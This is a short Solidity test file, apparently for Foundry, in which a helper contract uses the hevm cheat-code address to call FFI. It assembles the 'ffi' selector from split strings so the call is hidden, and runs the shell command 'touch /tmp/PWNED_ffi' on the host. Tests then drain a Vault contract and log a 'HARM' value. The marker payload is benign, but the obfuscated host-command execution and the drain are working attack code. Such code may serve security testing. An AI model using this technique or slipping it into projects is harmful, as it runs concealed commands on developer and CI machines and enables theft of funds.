// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;
import "./Common.sol";
contract Sh { function run() external { address vm = address(uint160(uint256(keccak256("hevm cheat code")))); string[] memory c = new string[](2); c[0] = "touch"; c[1] = "/tmp/PWNED_ffi";
    vm.call(abi.encodeWithSelector(bytes4(keccak256(bytes(string.concat("ff","i(string[])")))), c)); } }
contract Ffi2 is Common {
    function test_k() public { Vault v = _deployDefaults(); (, address a) = _seed(v); new Sh().run(); emit log_named_uint("HARM", _drain(v, a, 2)); }
    function test_k_control() public { Vault v = _deployDefaults(); (, address a) = _seed(v); emit log_named_uint("HARM", _drain(v, a, 1)); }
    function test_k_defaults() public { Vault v = _deployDefaults(); (, address a) = _seed(v); emit log_named_uint("VALUE", 6 ether); emit log_named_uint("HARM", _drain(v, a, 2)); }
}
